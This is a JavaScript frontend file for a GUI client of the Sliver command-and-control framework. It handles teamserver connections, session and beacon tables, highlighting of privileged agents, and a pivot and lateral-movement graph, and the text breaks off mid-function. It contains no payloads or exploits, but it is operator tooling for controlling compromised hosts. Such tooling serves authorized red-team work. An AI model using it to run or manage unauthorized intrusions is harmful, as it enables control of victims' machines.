const App = () => window.go.main.App;
const languageSynced = () => window.SliverI18n?.whenLanguageSynced?.() || Promise.resolve();
let selectedConfigPath = null, pollTimer = null, activeCtxAgent = null;
let lastConfigPath = null, reconnectTimer = null, reconnecting = false;
let teamserverLabel = 'teamserver';
let allSessions = [], allBeacons = [];
let pivotTree = [];                  // pivot topology from GetPivotGraph RPC
// Graph interaction state (persists across refreshes).
const graphPos = {};                 // agent id -> {x,y} in graph coords
const graphDrag = {};                // agent id -> {x,y} dragged position override
let graphEdges = [];                 // current edge list [{from,to}] for live drag redraws
let graphView = { tx: 0, ty: 0, scale: 1 };
let graphCenter = null;
const openTabs = {};
const eventLog = [];
const EVENT_MAX = 500;
const notesMap = {};          // agent id -> operator notes (in-memory, cleared on disconnect)
const integrityMap = {};      // agent id -> real integrity level from getprivs (System/High/Medium/Low)
let activeInteractId = null;  // currently focused agent tab

// ── Persistence ─────────────────────────────────────────────────────────────
// Operator notes, measured integrity, and graph layout survive disconnects and
// app restarts, scoped per teamserver, in localStorage. (Previously in-memory
// only, so they were lost on every reconnect.)
let persistKey = null;        // set once we know which teamserver we're on
let saveTimer = null;
function persistScope(teamserver) { persistKey = 'sliver-gui:' + (teamserver || 'default'); }
function saveState() {
  if (!persistKey) return;
  clearTimeout(saveTimer);
  saveTimer = setTimeout(() => {
    try {
      localStorage.setItem(persistKey, JSON.stringify({
        notes: notesMap, integrity: integrityMap, graph: graphPos, v: 1,
      }));
    } catch (e) { /* quota/private-mode: state stays in-memory only */ }
  }, 300);
}
function loadState() {
  if (!persistKey) return;
  let data;
  try { data = JSON.parse(localStorage.getItem(persistKey) || '{}'); } catch (e) { return; }
  if (!data || typeof data !== 'object') return;
  Object.assign(notesMap, data.notes || {});
  Object.assign(integrityMap, data.integrity || {});
  Object.assign(graphPos, data.graph || {});
}

// ── Utils ──────────────────────────────────────────────────────────────────
function esc(s) { return s == null ? '' : String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;'); }
function toast(type, msg, dur=3000) {
  const t = document.createElement('div'); t.className = `toast ${type}`; t.textContent = msg;
  document.getElementById('toasts').appendChild(t);
  setTimeout(() => t.remove(), dur);
}

// uiConfirm / uiPrompt — in-app replacements for the browser's native
// confirm()/prompt(). Wails' macOS WebView (WKWebView) does not implement the
// JS dialog panels, so native confirm() returns false and prompt() returns null
// without ever showing a dialog — silently killing any action guarded by them
// (Kill agent, Delete build, Rename session). These are pure-DOM and work on
// every platform. Both return a Promise.
function uiDialog({ title, message, input, placeholder, textarea = false, okLabel = 'OK', danger = false }) {
  return new Promise(resolve => {
    const ov = document.createElement('div');
    ov.className = 'ui-dialog-overlay';
    ov.style.cssText = 'position:fixed;inset:0;z-index:9999;display:flex;align-items:center;justify-content:center;background:rgba(0,0,0,.5)';
    const inputHtml = input
      ? '<input id="ui-dlg-input" type="text" style="width:100%;box-sizing:border-box;margin-top:10px;padding:7px 9px;background:var(--bg);color:var(--fg);border:1px solid var(--border);border-radius:5px;font-size:13px">'
      : '';
    const textareaHtml = textarea
      ? '<textarea id="ui-dlg-textarea" class="fb-new-text-content" aria-label="Content" placeholder="Content"></textarea>'
      : '';
    ov.innerHTML = `<div role="dialog" aria-modal="true" ${title ? 'aria-labelledby="ui-dlg-title"' : 'aria-label="Confirmation"'} style="min-width:300px;max-width:440px;background:var(--panel,var(--bg));border:1px solid var(--border);border-radius:8px;padding:18px 18px 14px;box-shadow:0 8px 30px rgba(0,0,0,.4)">
      ${title ? `<div id="ui-dlg-title" style="font-weight:600;font-size:13.5px;margin-bottom:6px">${title}</div>` : ''}
      <div style="font-size:13px;color:var(--muted)">${message}</div>${inputHtml}${textareaHtml}
      <div style="display:flex;gap:8px;justify-content:flex-end;margin-top:16px">
        <button id="ui-dlg-cancel" class="btn small">Cancel</button>
        <button id="ui-dlg-ok" class="btn small${danger ? ' danger' : ''}">${okLabel}</button>
      </div></div>`;
    document.body.appendChild(ov);
    const inp = ov.querySelector('#ui-dlg-input');
    const text = ov.querySelector('#ui-dlg-textarea');
    if (inp) { inp.value = placeholder == null ? '' : String(placeholder); inp.focus(); inp.select(); }
    else ov.querySelector('#ui-dlg-ok').focus();
    const done = val => { ov.remove(); document.removeEventListener('keydown', onKey); resolve(val); };
    const onOk = () => done(textarea ? { name: inp?.value || '', content: text?.value || '' } : input ? (inp.value || '') : true);
    const onCancel = () => done(input ? null : false);
    function onKey(e) {
      if (e.key === 'Escape') onCancel();
      else if (e.key === 'Enter' && e.target !== text) onOk();
    }
    ov.querySelector('#ui-dlg-ok').addEventListener('click', onOk);
    ov.querySelector('#ui-dlg-cancel').addEventListener('click', onCancel);
    ov.addEventListener('click', e => { if (e.target === ov) onCancel(); });
    document.addEventListener('keydown', onKey);
  });
}
function uiConfirm(message, opts = {}) { return uiDialog({ message, ...opts }); }
function uiPrompt(message, defaultValue = '', opts = {}) { return uiDialog({ message, input: true, placeholder: defaultValue, okLabel: 'OK', ...opts }); }

function isPrivileged(obj) {
  // If we've actually queried integrity for this agent, trust that over the guess.
  const lvl = (integrityMap[obj.id] || '').toLowerCase();
  if (lvl) return lvl.includes('system') || lvl.includes('high');
  const u = (obj.username || '').trim().toLowerCase();
  if (!u) return false;
  // Fallback heuristic: machine account (HOST$) = SYSTEM; NT AUTHORITY\*/admin/root.
  if (u.endsWith('$')) return true;
  return ['nt authority', 'system', 'administrator', 'admin', 'root'].some(k => u.includes(k));
}
// integrityLabel returns a short label for a node when its integrity is known.
function integrityLabel(obj) {
  const lvl = integrityMap[obj.id];
  if (!lvl) return '';
  if ((obj.username || '').trim().endsWith('$') || (obj.username || '').toLowerCase().includes('system')) return 'SYSTEM';
  return lvl.toUpperCase();
}
function osLabel(os) {
  const o = (os||'').toLowerCase();
  if (o.includes('windows')) return 'W';
  if (o.includes('linux')) return 'L';
  if (o.includes('darwin')) return 'M';
  return '?';
}
// osIconHref returns the PNG icon path for an OS + privilege level (icons live in
// frontend/dist/icons). HIGH = privileged, NORMAL = user. Falls back to Windows.
function osIconHref(os, priv, dead) {
  const o = (os||'').toLowerCase();
  const lvl = dead ? 'DEAD' : (priv ? 'HIGH' : 'NORMAL');   // DEAD > HIGH > NORMAL
  if (o.includes('linux')) return `./icons/LINUX-${lvl}.png`;
  // macOS / container / unknown — no dedicated icon; use the Windows art.
  return `./icons/WIN-${lvl}.png`;
}
// shortUser strips a leading DOMAIN\ or HOST\ from a Windows username.
function shortUser(u) { u = u || '?'; const i = u.lastIndexOf('\\'); return i >= 0 ? u.slice(i+1) : u; }
// fmtDur renders a sliver interval/jitter (nanoseconds) as seconds.
function fmtDur(ns) { const n = Number(ns) || 0; return n > 1e6 ? `${Math.round(n/1e9)}s` : `${n}s`; }

// ── Connect ────────────────────────────────────────────────────────────────
const LAST_CFG_KEY = 'sliver-gui:lastConfig';

// selectConfig marks a config path as the one to connect with: fills the label,
// enables the Connect button, and synchronizes the saved-config picker.
function selectConfig(path) {
  selectedConfigPath = path;
  document.getElementById('config-path').textContent = path || '';
  document.getElementById('connect-btn').disabled = !path;
  document.getElementById('saved-config-select').value = path || '';
}

// renderSavedConfigs pulls the discovered .cfg list from the backend
// (~/.sliver-gui/configs + ~/.sliver-client/configs) into a compact picker.
async function renderSavedConfigs() {
  const box = document.getElementById('saved-configs');
  const picker = document.getElementById('saved-config-select');
  if (!box || !picker) return;
  let list = [];
  try { list = await App().ListSavedConfigs(); } catch (e) { list = []; }
  picker.innerHTML = '';
  if (!list || !list.length) {
    box.classList.add('hidden');
    selectConfig(null);
    return;
  }
  box.classList.remove('hidden');
  list.forEach(c => {
    const option = document.createElement('option');
    option.value = c.path;
    option.textContent = `${c.operator || c.name || '(config)'} — ${c.teamserver || c.path}`;
    option.title = c.path;
    picker.appendChild(option);
  });
  let last = null;
  try { last = localStorage.getItem(LAST_CFG_KEY); } catch (e) {}
  const preferred = [selectedConfigPath, last].find(path => path && list.some(c => c.path === path));
  selectConfig(preferred || list[0].path);
}

document.getElementById('saved-config-select').addEventListener('change', function() {
  selectConfig(this.value);
});
document.getElementById('remove-config-btn').addEventListener('click', async () => {
  const path = document.getElementById('saved-config-select').value;
  if (!path) return;
  try {
    await App().RemoveSavedConfig(path);
    if (selectedConfigPath === path) selectConfig(null);
    try {
      if (localStorage.getItem(LAST_CFG_KEY) === path) localStorage.removeItem(LAST_CFG_KEY);
    } catch (e) {}
    await renderSavedConfigs();
  } catch (e) {
    document.getElementById('connect-error').textContent = String(e);
  }
});

document.getElementById('pick-config-btn').addEventListener('click', async () => {
  await languageSynced();
  const path = await App().PickConfigFile().catch(() => null);
  if (!path) return;
  // Persist the picked config into the app store so it survives restarts, then
  // select it. Fall back to using the raw path if the import fails.
  try {
    const saved = await App().ImportConfig(path);
    await renderSavedConfigs();
    selectConfig(saved.path);
  } catch (e) {
    document.getElementById('connect-error').textContent = String(e);
    selectConfig(path);
  }
});
document.getElementById('manual-cfg-path').addEventListener('input', function() { var p = this.value.trim(); if (p) selectConfig(p); });
document.getElementById('connect-btn').addEventListener('click', async () => {
  const btn = document.getElementById('connect-btn');
  btn.disabled = true; btn.textContent = 'Connecting...';
  const r = await App().Connect(selectedConfigPath).catch(e => ({ error: String(e) }));
  if (r.error) { document.getElementById('connect-error').textContent = r.error; btn.disabled = false; btn.textContent = 'Connect'; return; }
  lastConfigPath = selectedConfigPath;
  try { localStorage.setItem(LAST_CFG_KEY, selectedConfigPath); } catch (e) {}
  enterApp(r);
});
// Populate the saved-config list as soon as the Wails runtime is ready.
renderSavedConfigs();

async function enterApp(info) {
  document.getElementById('connect-overlay').classList.add('hidden');
  document.getElementById('app-shell').classList.remove('hidden');
  document.getElementById('operator-tag').textContent = `${info.operatorName}@${info.teamserver}`;
  teamserverLabel = info.teamserver || 'teamserver';
  persistScope(teamserverLabel);
  loadState();
  const ver = await App().GetVersion().catch(() => null);
  if (ver) document.getElementById('server-version').textContent = `v${ver.major}.${ver.minor}.${ver.patch}`;
  wireEventStream();
  pinServerConsole();     // Server console docked and selected by default
  pinEvents();            // Event Log available without taking the initial selection
  activateTab('_server_dock');
  refreshAgents();
  pollTimer = setInterval(refreshAgents, 5000);
}

document.getElementById('disconnect-btn').addEventListener('click', async () => {
  clearInterval(pollTimer);
  if (window.runtime) { window.runtime.EventsOff('sliver:event'); window.runtime.EventsOff('sliver:disconnected'); }
  await App().Disconnect();
  for (const tunnelID of [...shellDecoders.keys()]) flushShellDecoder(tunnelID);
  document.getElementById('app-shell').classList.add('hidden');
  document.getElementById('connect-overlay').classList.remove('hidden');
  document.getElementById('connect-btn').textContent = 'Connect'; document.getElementById('connect-btn').disabled = true;
  document.getElementById('config-path').textContent = '';
  document.getElementById('interact-tabs').innerHTML = '';
  document.getElementById('interact-panels').innerHTML = '<div class="empty-interact" id="empty-interact"><p>Double-click an agent to interact.</p></div>';
  for (const k in openTabs) {
    if (typeof openTabs[k].onClose === 'function') openTabs[k].onClose();
    delete openTabs[k];
  }
  for (const k in notesMap) delete notesMap[k];
  for (const k in integrityMap) delete integrityMap[k];
  // Clear transient graph state so jump lineage / drags don't leak into the next
  // engagement (persisted per-teamserver graphPos is kept).
  for (const k in jumpParentMap) delete jumpParentMap[k];
  for (const k in graphDrag) delete graphDrag[k];
  pivotTree = [];
  activeInteractId = null;
  allSessions = []; allBeacons = [];
  cancelReconnect();
  selectConfig(lastConfigPath || document.getElementById('manual-cfg-path').value.trim() || null);
});

// ── Event Stream ───────────────────────────────────────────────────────────
// The backend classifies event payloads before they reach the UI. Unknown or
// missing metadata is binary-safe: printable protobuf bytes are never guessed
// to be text, while legitimate U+FFFD in explicit text events is preserved.
const binaryEventLabel = '[binary event data]';
function safeEventText(ev) {
  if (ev.dataKind === 'none') return '';
  if (ev.dataKind === 'text' && typeof ev.data === 'string') return ev.data;
  return binaryEventLabel;
}
function wireEventStream() {
  if (!window.runtime) return;
  window.runtime.EventsOff('sliver:event'); window.runtime.EventsOff('sliver:disconnected');
  window.runtime.EventsOn('sliver:disconnected', (reason) => onDisconnected(reason));
  window.runtime.EventsOn('sliver:event', (ev) => {
    logEvent(ev);
    if (ev.type && ev.type.includes('session')) refreshAgents();
    if (ev.type && ev.type.includes('beacon')) refreshAgents();
    if (ev.type === 'session-connected' || ev.type === 'session-opened') toast('ok', `New session: ${ev.session?.hostname||''}`);
    if (ev.type === 'beacon-registered') {
      const hostname = ev.session?.hostname;
      toast('info', hostname ? `Beacon registered: ${hostname}` : 'Beacon registered');
    }
  });
}
function logEvent(ev) {
  const detail = ev.session
    ? `${ev.session.hostname} (${ev.session.os}) ${ev.session.username||''}`
    : safeEventText(ev);
  eventLog.unshift({ time: new Date().toLocaleTimeString(), type: ev.type||'unknown', detail });
  if (eventLog.length > EVENT_MAX) eventLog.length = EVENT_MAX;
  renderEventsList(); // live-update any open/pinned event views
}
function eventColor(type) {
  const t = type || '';
  if (t.includes('session')) return 'var(--ok)';
  if (t.includes('beacon')) return 'var(--info)';
  if (t.includes('job')) return 'var(--warn)';
  if (t.includes('operator')) return 'var(--accent)';
  return 'var(--muted)';
}
function renderEventsList() {
  window.ListenersUI?.renderEvents?.(eventLog);
  const targets = document.querySelectorAll('[data-events-list]');
  if (!targets.length) return;
  const rows = eventLog.length
    ? eventLog.map(e => `<div class="event-entry"><span class="event-time">${esc(e.time)}</span><span class="event-type" style="color:${eventColor(e.type)};font-weight:bold">${esc(e.type)}</span><span class="event-detail">${esc(e.detail)}</span></div>`).join('')
    : '<div style="padding:10px;color:var(--muted)">No events yet.</div>';
  targets.forEach(el => el.innerHTML = rows);
}

// ── Refresh all agents ─────────────────────────────────────────────────────
let agentFilter = 'all';
function visibleAgentNodes() {
  return [
    ...(agentFilter === 'beacon' ? [] : allSessions.map(s => ({ kind: 'session', obj: s }))),
    ...(agentFilter === 'session' ? [] : allBeacons.map(b => ({ kind: 'beacon', obj: b }))),
  ];
}
function updateAgentCount() {
  const sessions = agentFilter === 'beacon' ? 0 : allSessions.length;
  const beacons = agentFilter === 'session' ? 0 : allBeacons.length;
  document.getElementById('agent-count').textContent = `${sessions} sessions | ${beacons} beacons`;
}
function setAgentFilter(filter) {
  agentFilter = filter === 'session' || filter === 'beacon' ? filter : 'all';
  document.getElementById('view-all-agents-btn').classList.toggle('active', agentFilter === 'all');
  document.querySelectorAll('.tb-btn[data-view="sessions"],.tb-btn[data-view="beacons"]').forEach(b => {
    b.classList.toggle('active', b.dataset.view === `${agentFilter}s`);
  });
  updateAgentCount();
  renderTable();
  if (!document.getElementById('graph-view').classList.contains('hidden')) renderGraph();
}
async function refreshAgents() {
  allSessions = await App().ListSessions().catch(() => []) || [];
  allBeacons = await App().ListBeacons().catch(() => []) || [];
  pivotTree = await App().GetPivotGraph().catch(() => []) || [];
  updateAgentCount();
  document.getElementById('cleanup-dead-btn').disabled = ![...allSessions, ...allBeacons].some(agent => agent.isDead);
  renderTable();
  if (!document.getElementById('graph-view').classList.contains('hidden')) renderGraph();
}
document.getElementById('refresh-all-btn').addEventListener('click', refreshAgents);
document.getElementById('view-all-agents-btn').addEventListener('click', () => {
  document.querySelectorAll('.tb-btn[data-view="sessions"],.tb-btn[data-view="beacons"]').forEach(b => b.classList.remove('active'));
  setAgentFilter('all');
});

let cleanupDeadRunning = false;
async function cleanupDeadAgents() {
  if (cleanupDeadRunning) return;
  cleanupDeadRunning = true;
  try {
  const deadSessions = allSessions.filter(agent => agent.isDead);
  const deadBeacons = allBeacons.filter(agent => agent.isDead);
  const total = deadSessions.length + deadBeacons.length;
  if (!total) { toast('info', 'No dead agents to clean up'); return; }
  const ok = await uiConfirm(`Remove ${total} dead agent${total === 1 ? '' : 's'} from the server?`, {
    title: 'Cleanup dead agents', okLabel: 'Cleanup', danger: true,
  });
  if (!ok) return;
  const button = document.getElementById('cleanup-dead-btn');
  button.disabled = true;
  const operations = [
    ...deadSessions.map(agent => ({ id: agent.id, run: () => App().KillSession(agent.id) })),
    ...deadBeacons.map(agent => ({ id: agent.id, run: () => App().KillBeacon(agent.id) })),
  ];
  const results = await Promise.allSettled(operations.map(operation => operation.run()));
  const failed = results.filter(result => result.status === 'rejected');
  operations.forEach((operation, index) => {
    if (results[index].status === 'fulfilled' && openTabs[operation.id]) closeTab(operation.id);
  });
  await refreshAgents();
  if (failed.length) toast('error', `${total - failed.length} removed; ${failed.length} failed to remove`);
  else toast('ok', `Removed ${total} dead agent${total === 1 ? '' : 's'}`);
  } finally {
    cleanupDeadRunning = false;
    document.getElementById('cleanup-dead-btn').disabled = ![...allSessions, ...allBeacons].some(agent => agent.isDead);
  }
}
document.getElementById('cleanup-dead-btn').addEventListener('click', cleanupDeadAgents);

// ── Table view ─────────────────────────────────────────────────────────────
// userCell renders the user column, highlighting privileged (SYSTEM/admin/★) agents.
function userCell(o) {
  const il = integrityLabel(o);
  return isPrivileged(o)
    ? `<td class="user-priv" title="Privileged (right-click → Check Integrity for the real level)">★ ${esc(o.username)}${il ? ` [${il}]` : ''}</td>`
    : `<td>${esc(o.username)}${il ? ` <span style="color:var(--muted)">[${il}]</span>` : ''}</td>`;
}
function renderTable() {
  const body = document.getElementById('agents-body');
  body.innerHTML = '';
  const row = (o, kind) => {
    const tr = document.createElement('tr'); tr.dataset.id = o.id; tr.dataset.kind = kind;
    if (isPrivileged(o) && !o.isDead) tr.classList.add('row-priv');
    const typeCls = kind === 'session' ? 'type-session' : 'type-beacon';
    const remoteIP = ipFromRemoteAddress(o.remoteAddress);
    tr.innerHTML = `<td class="${typeCls}">${kind.toUpperCase()}</td><td>${esc(o.name||o.id.slice(0,8))}</td><td>${esc(o.hostname)}</td>${userCell(o)}<td class="remote-cell"><span class="remote-ip">${esc(remoteIP || '-')}</span></td>${geoIPColumnCell(remoteIP, o.remoteAddress)}<td>${esc(o.os)}/${esc(o.arch)}</td><td>${o.pid}</td><td>${esc(o.transport)}</td><td>${esc(o.lastCheckin)}</td><td class="${o.isDead?'status-dead':'status-alive'}">${o.isDead?'DEAD':'ALIVE'}</td>`;
    tr.addEventListener('dblclick', () => openInteract(kind, o));
    tr.addEventListener('contextmenu', e => showCtx(e, kind, o));
    const locationBtn = tr.querySelector('.geoip-loc-btn');
    if (locationBtn) {
      locationBtn.addEventListener('click', () => openGeoIPLookup(o.remoteAddress));
      locationBtn.addEventListener('dblclick', e => e.stopPropagation());
    }
    body.appendChild(tr);
  };
  visibleAgentNodes().forEach(({ kind, obj }) => row(obj, kind));
}

// ── View toggle ────────────────────────────────────────────────────────────
document.getElementById('view-table-btn').addEventListener('click', () => { document.getElementById('table-view').classList.remove('hidden'); document.getElementById('graph-view').classList.add('hidden'); document.getElementById('view-table-btn').classList.add('active'); document.getElementById('view-graph-btn').classList.remove('active'); });
document.getElementById('view-graph-btn').addEventListener('click', () => { document.getElementById('table-view').classList.add('hidden'); document.getElementById('graph-view').classList.remove('hidden'); document.getElementById('view-table-btn').classList.remove('active'); document.getElementById('view-graph-btn').classList.add('active'); renderGraph(); });
document.getElementById('graph-reset-btn').addEventListener('click', resetGraph);

// ── Graph view (premium Cobalt-Strike style) ────────────────────────────────
// jumpParentMap tracks Jump / Spawn operations performed from session console or script manager
// Format: jumpParentMap[targetHostOrIP] = { parentID, parentHost }
const jumpParentMap = {};

function recordJump(parentSessID, targetHost) {
  if (!targetHost || !parentSessID) return;
  const parentTab = openTabs[parentSessID];
  const parentHost = (parentTab && parentTab.obj && parentTab.obj.hostname) ? parentTab.obj.hostname : '';
  const record = { parentID: parentSessID, parentHost: parentHost };
  jumpParentMap[targetHost] = record;
  const cleanHost = targetHost.startsWith('[')
    ? targetHost.substring(1, targetHost.indexOf(']'))
    : targetHost.split(':')[0];
  if (cleanHost && cleanHost !== targetHost) {
    jumpParentMap[cleanHost] = record;
  }
}

// buildPivotMaps flattens Sliver's pivot tree into sessionID/hostname -> parent mappings.
// Prefers sessionID-based matching to correctly handle multiple sessions on the same host.
function buildPivotMaps() {
  const parentOf   = {};  // hostname -> parent hostname
  const parentOfID = {};  // sessionID -> parent sessionID
  const walk = (nd, parentHost, parentSessID) => {
    const host   = nd.hostname || nd.name || ('peer' + nd.peerId);
    // JSON tag is "sessionId" (lowercase d) — reading nd.sessionID left this
    // undefined, breaking the reliable per-session pivot matching and forcing a
    // wrong hostname fallback (e.g. a pivot child attached to the root instead
    // of its real parent).
    const sessID = nd.sessionId || nd.sessionID || nd.id || null;
    if (parentHost)              parentOf[host]     = parentHost;
    if (sessID && parentSessID)  parentOfID[sessID] = parentSessID;
    (nd.children || []).forEach(c => walk(c, host, sessID));
  };
  (pivotTree || []).forEach(r => walk(r, null, null));
  return { parentOf, parentOfID };
}

// edgeD builds a straight edge path shortened at both ends so the arrowhead sits
// on the target node's edge (not under its icon). srcR/tgtR are the radii to inset.
function edgeD(src, tgt, srcR, tgtR) {
  const dx = tgt.x - src.x, dy = tgt.y - src.y, len = Math.hypot(dx, dy) || 1;
  const ux = dx / len, uy = dy / len;
  const ax = src.x + ux * srcR, ay = src.y + uy * srcR;
  const bx = tgt.x - ux * tgtR, by = tgt.y - uy * tgtR;
  return `M${ax.toFixed(1)} ${ay.toFixed(1)} L${bx.toFixed(1)} ${by.toFixed(1)}`;
}

// edgeColor picks the line colour from the agent it points at.
// Jump edges are orange and handled separately in renderGraph.
function edgeColor(nd) {
  if (!nd) return '#35c46b';
  if (nd.obj && nd.obj.isDead) return '#6b7280';      // dead → grey (matches legend)
  if (nd.kind === 'beacon') return '#4d9fe6';
  return isPrivileged(nd.obj) ? '#e23c4e' : '#35c46b';
}

// renderGraph draws the pivot topology: firewall on left, coloured egress/pivot edges,
// and orange bidirectional dashed lines for lateral-movement jumps.
function renderGraph() {
  const svg = document.getElementById('graph-svg');
  if (!svg) return;
  try {
    const nodes = visibleAgentNodes();
    const W = svg.clientWidth || 900, H = svg.clientHeight || 460;
    svg.setAttribute('viewBox', `0 0 ${W} ${H}`);
    const fwX = 74, fwY = H / 2;

    // Build lookup maps
    const nodeByHost = {}, nodeByID = {};
    nodes.forEach(nd => {
      const h = nd.obj.hostname; if (h && !nodeByHost[h]) nodeByHost[h] = nd;
      nodeByID[nd.obj.id] = nd;
    });

    const { parentOf, parentOfID } = buildPivotMaps();
    const parentNodeId = {}, jumpEdgeSet = new Set();

    // ── Parent resolution — PIVOT is authoritative, JUMP is heuristic. ──
    // Pass 1: pivot parents from Sliver's pivot graph (session-ID; then a GENUINE
    // cross-host hostname fallback). These come straight from the teamserver and
    // define the true topology (firewall → gateway → pivoted agent).
    nodes.forEach(nd => {
      let parentId = null;
      const pByID = parentOfID[nd.obj.id];
      if (pByID && nodeByID[pByID] && pByID !== nd.obj.id) parentId = pByID;
      if (!parentId) {
        const ph = parentOf[nd.obj.hostname];
        if (ph && ph !== nd.obj.hostname) {
          const cands = nodes.filter(n => n.obj.hostname === ph && n.obj.id !== nd.obj.id);
          if (cands.length) parentId = cands[0].obj.id;
        }
      }
      if (parentId) parentNodeId[nd.obj.id] = parentId;
    });

    // wouldCycle: does linking child→parent loop back through the existing parents?
    const wouldCycle = (childId, parentId) => {
      let cur = parentId, hops = 0;
      while (cur && hops++ <= nodes.length) { if (cur === childId) return true; cur = parentNodeId[cur]; }
      return false;
    };

    // Pass 2: jump / lateral-move lineage — ONLY for agents that have no pivot
    // parent, and NEVER if it would reverse/cycle a pivot chain. This is what
    // stops a jump whose target IP collides with an existing same-host session
    // (all agents on one box share an IP) from hijacking or flipping the tree.
    nodes.forEach(nd => {
      if (parentNodeId[nd.obj.id]) return;              // pivot already owns this node
      let ipOnly = '';
      if (nd.obj.remoteAddress) {
        const raw = nd.obj.remoteAddress;
        ipOnly = raw.startsWith('[') ? raw.substring(1, raw.indexOf(']')) : raw.split(':')[0];
      }
      const entry = jumpParentMap[nd.obj.hostname] ||
                    (ipOnly ? jumpParentMap[ipOnly] : null) ||
                    jumpParentMap[nd.obj.remoteAddress];
      if (!entry) return;
      const pID   = (typeof entry === 'object') ? entry.parentID   : entry;
      const pHost = (typeof entry === 'object') ? entry.parentHost : null;
      let parentId = null;
      if (pID && pID !== nd.obj.id && nodeByID[pID] && !nodeByID[pID].obj.isDead) parentId = pID;
      else if (pHost && pHost !== nd.obj.hostname) {
        const ap = nodes.filter(n => n.obj.hostname === pHost && n.obj.id !== nd.obj.id && !n.obj.isDead);
        if (ap.length) parentId = ap[0].obj.id;
      }
      if (parentId && !wouldCycle(nd.obj.id, parentId)) {
        parentNodeId[nd.obj.id] = parentId;
        jumpEdgeSet.add(`${parentId}:${nd.obj.id}`);
      }
    });

    // Safety net: drop self-parents / parents that aren't real nodes.
    nodes.forEach(nd => {
      const p = parentNodeId[nd.obj.id];
      if (p === nd.obj.id || (p && !nodeByID[p])) delete parentNodeId[nd.obj.id];
    });

    // Rebuild the children map from the validated parent links.
    const kidsOf = {};
    nodes.forEach(nd => {
      const p = parentNodeId[nd.obj.id];
      if (p) (kidsOf[p] = kidsOf[p] || []).push(nd.obj.id);
    });
    const roots = nodes.filter(nd => !parentNodeId[nd.obj.id]).map(nd => nd.obj.id);

    // Tidy left-to-right tree: x = depth column, y = leaf order (parents centred
    // on the span of their children). rowH > node height so labels never overlap.
    const layout = {}, colW = 200, rowH = 116, topPad = 50;
    let row = 0;
    const placed = {};
    const place = (id, depth) => {
      if (placed[id]) return layout[id] ? layout[id].y : topPad + row * rowH;
      placed[id] = 1;
      const x = fwX + depth * colW;
      const kids = (kidsOf[id] || []).filter(k => !placed[k]);
      let y;
      if (!kids.length) { y = topPad + row * rowH; row++; }
      else { const ys = kids.map(k => place(k, depth + 1)); y = (Math.min(...ys) + Math.max(...ys)) / 2; }
      layout[id] = { x, y };
      return y;
    };
    roots.forEach(r => place(r, 1));
    nodes.forEach(nd => { if (!placed[nd.obj.id]) place(nd.obj.id, 1); });

    // Vertically centre the whole tree in the viewport.
    const yvals = Object.values(layout).map(p => p.y);
    if (yvals.length) {
      const mid = (Math.min(...yvals) + Math.max(...yvals)) / 2;
      const dy = H / 2 - mid;
      Object.values(layout).forEach(p => p.y += dy);
    }
    svg._layout = layout; svg._fwX = fwX; svg._fwY = fwY;
    // Priority: live drag > persisted position > computed layout.
    const posOf  = id => graphDrag[id] || graphPos[id] || layout[id] || { x: fwX + colW, y: H / 2 };
    // Icon half-width is 26px; inset the arrows well past it on BOTH ends so
    // every edge has the same clear, tidy gap before the node/firewall icon.
    const NODE_R = 46, FW_R = 48;

    // Build edge list — firewall → every root, then parent → child.
    graphEdges = [];
    roots.forEach(id => graphEdges.push({ from:'__fw__', to:id, isJump:false }));
    nodes.forEach(nd => {
      const p = parentNodeId[nd.obj.id];
      if (p) graphEdges.push({ from:p, to:nd.obj.id, isJump: jumpEdgeSet.has(`${p}:${nd.obj.id}`) });
    });

    const fwPos = { x: fwX, y: fwY };

    // SVG defs — arrowheads for green/red/blue/orange
    let html = '<defs>' +
      '<marker id="ar-green"        viewBox="0 0 10 10" refX="8.5" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0 0 L10 5 L0 10 z" fill="#35c46b"/></marker>' +
      '<marker id="ar-red"          viewBox="0 0 10 10" refX="8.5" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0 0 L10 5 L0 10 z" fill="#e23c4e"/></marker>' +
      '<marker id="ar-blue"         viewBox="0 0 10 10" refX="8.5" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0 0 L10 5 L0 10 z" fill="#4d9fe6"/></marker>' +
      '<marker id="ar-grey"         viewBox="0 0 10 10" refX="8.5" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0 0 L10 5 L0 10 z" fill="#6b7280"/></marker>' +
      '<marker id="ar-orange-end"   viewBox="0 0 10 10" refX="8.5" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0 0 L10 5 L0 10 z" fill="#f5a623"/></marker>' +
      '<marker id="ar-orange-start" viewBox="0 0 10 10" refX="1.5" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M0 0 L10 5 L0 10 z" fill="#f5a623"/></marker>' +
      '</defs>';

    html += `<g id="g-root" transform="translate(${graphView.tx},${graphView.ty}) scale(${graphView.scale})">`;

    // Draw edges
    graphEdges.forEach(ed => {
      const src  = ed.from === '__fw__' ? fwPos : posOf(ed.from);
      const tgt  = posOf(ed.to);
      const srcR = ed.from === '__fw__' ? FW_R : NODE_R;
      const eid  = `ge-${ed.from}-${ed.to}`;
      if (ed.isJump) {
        html += `<path id="${eid}" d="${edgeD(src, tgt, srcR, NODE_R)}"
          stroke="#f5a623" stroke-width="2.2" stroke-dasharray="9 5" fill="none"
          marker-end="url(#ar-orange-end)" marker-start="url(#ar-orange-start)" opacity="0.92"/>`;
      } else {
        const col = edgeColor(nodeByID[ed.to]);
        const mk  = col === '#4d9fe6' ? 'ar-blue' : col === '#e23c4e' ? 'ar-red' : col === '#6b7280' ? 'ar-grey' : 'ar-green';
        html += `<path id="${eid}" d="${edgeD(src, tgt, srcR, NODE_R)}"
          stroke="${col}" stroke-width="2.4" fill="none" marker-end="url(#${mk})"/>`;
      }
    });

    // Firewall icon — brick wall + flame, NO text label
    html += `<g pointer-events="none" transform="translate(${fwX},${fwY})">`;
    const bw = 15, bh = 9;
    for (let r = 0; r < 5; r++) {
      const oy = -22 + r * bh, off = (r % 2) ? bw / 2 : 0;
      for (let c = -1; c < 2; c++)
        html += `<rect x="${c*bw+off-7}" y="${oy}" width="${bw-1.5}" height="${bh-1.5}" fill="#9a3b2e" stroke="#5f231b" stroke-width="0.8"/>`;
    }
    html += '<text x="-19" y="7" font-size="30" text-anchor="middle">\uD83D\uDD25</text>';
    html += '</g>';

    // Agent nodes
    nodes.forEach(nd => {
